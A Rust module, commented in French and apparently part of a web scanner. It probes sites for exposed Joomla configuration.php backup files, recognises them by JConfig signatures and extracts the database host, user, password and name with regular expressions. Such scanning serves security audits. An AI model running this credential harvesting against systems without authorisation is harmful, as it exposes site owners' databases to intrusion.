//! Détection et extraction de configuration.php Joomla exposé

#![allow(dead_code)]

use crate::concurrency::ConcurrencyControl;
use crate::errors::FetchError;
use crate::fetch::FingerprintPool;
use dashmap::DashMap;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, OnceLock};

static JOOMLA_BUDGETS: OnceLock<Arc<DashMap<String, AtomicUsize>>> = OnceLock::new();

fn get_joomla_budgets() -> &'static Arc<DashMap<String, AtomicUsize>> {
    JOOMLA_BUDGETS.get_or_init(|| Arc::new(DashMap::new()))
}

pub(crate) fn consume_joomla_budget(host: &str, amount: usize) {
    let budgets = get_joomla_budgets();
    let entry = budgets.entry(host.to_string()).or_insert_with(|| {
        AtomicUsize::new(crate::config::JOOMLA_BUDGET_PER_HOST)
    });
    
    loop {
        let current = entry.load(Ordering::Relaxed);
        if current == 0 {
            break;
        }
        let to_sub = amount.min(current);
        let new_val = current - to_sub;
        match entry.compare_exchange_weak(current, new_val, Ordering::Relaxed, Ordering::Relaxed) {
            Ok(_) => break,
            Err(_) => continue,
        }
    }
}

pub(crate) fn get_remaining_joomla_budget(host: &str) -> usize {
    let budgets = get_joomla_budgets();
    budgets.get(host)
        .map(|e| e.load(Ordering::Relaxed))
        .unwrap_or(crate::config::JOOMLA_BUDGET_PER_HOST)
}

/// Variantes de configuration.php à tester
const JOOMLA_CONFIG_PATHS: &[&str] = &[
    "/configuration.php~",
    "/configuration.php.bak",
    "/configuration.php.txt",
    "/configuration.php.old",
    "/configuration.php.save",
    "/administrator/configuration.php~",
    "/administrator/configuration.php.bak",
    "/administrator/configuration.php.txt",
];

/// Signatures Joomla dans configuration.php
const JOOMLA_SIGNATURES: &[&str] = &[
    "class JConfig",
    "public $host",
    "public $password",
];

/// Teste les variantes de configuration.php Joomla exposées
pub async fn test_joomla(
    pool: &FingerprintPool,
    concurrency: &ConcurrencyControl,
    base: &str,
    host: &str,
) -> Result<Vec<(String, String)>, FetchError> {
    let mut findings = Vec::new();
    
    let budget_remaining = get_remaining_joomla_budget(host);
    if budget_remaining == 0 {
        return Ok(findings);
    }
    
    let to_test = JOOMLA_CONFIG_PATHS.len().min(budget_remaining);
    consume_joomla_budget(host, to_test);
    
    for path in JOOMLA_CONFIG_PATHS.iter().take(to_test) {
        let url = format!("{}{}", base, path);
        
        match crate::pipeline::fetch_limited(pool, concurrency, host, &url).await {
            Ok(response) if response.is_success() => {
                let body = response.text().unwrap_or_default();
                
                // Vérifier signatures Joomla
                if is_joomla_config(&body) {
                    findings.push((url, body));
                }
            }
            _ => continue,
        }
    }
    
    Ok(findings)
}

/// Vérifie si un corps de réponse est un configuration.php Joomla
fn is_joomla_config(body: &str) -> bool {
    // Signature obligatoire : class JConfig
    if !body.contains("class JConfig") {
        return false;
    }
    
    // Au moins un champ credential présent (pas forcément tous)
    body.contains("public $host") 
        || body.contains("public $user") 
        || body.contains("public $password")
        || body.contains("public $db")
}

/// Extrait les credentials DB de configuration.php Joomla
pub fn extract_joomla_credentials(body: &str) -> Option<(String, String, String, String)> {
    use once_cell::sync::Lazy;
    use regex::Regex;
    
    static RE_HOST: Lazy<Option<Regex>> = Lazy::new(|| {
        Regex::new(r#"public\s+\$host\s*=\s*['"]([^'"]+)['"]"#).ok()
    });
    static RE_USER: Lazy<Option<Regex>> = Lazy::new(|| {
        Regex::new(r#"public\s+\$user\s*=\s*['"]([^'"]+)['"]"#).ok()
    });
    static RE_PASS: Lazy<Option<Regex>> = Lazy::new(|| {
        Regex::new(r#"public\s+\$password\s*=\s*['"]([^'"]+)['"]"#).ok()
    });
    static RE_DB: Lazy<Option<Regex>> = Lazy::new(|| {
        Regex::new(r#"public\s+\$db\s*=\s*['"]([^'"]+)['"]"#).ok()
    });
    
    let host = RE_HOST.as_ref()?.captures(body)?.get(1)?.as_str().to_string();
    let user = RE_USER.as_ref()?.captures(body)?.get(1)?.as_str().to_string();
    let pass = RE_PASS.as_ref()?.captures(body)?.get(1)?.as_str().to_string();
    
    // DB optionnel
    let db = RE_DB.as_ref()
        .and_then(|re| re.captures(body))
        .and_then(|cap| cap.get(1))
        .map(|m| m.as_str().to_string())
        .unwrap_or_default();
    
    Some((host, user, pass, db))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_is_joomla_config() {
        let body = r#"
            <?php
            class JConfig {
                public $host = 'localhost';
                public $user = 'joomla_user';
                public $password = 'secret123';
                public $db = 'joomla_db';
                public $dbprefix = 'jos_';
                public $secret = 'abcdef123456';
            }
        "#;
        
        assert!(is_joomla_config(body));
    }

    #[test]
    fn test_is_not_joomla_config() {
        let body = r#"
            <!DOCTYPE html>
            <html><body>
            <h1>File not found</h1>
            </body></html>
        "#;
        
        assert!(!is_joomla_config(body));
    }
}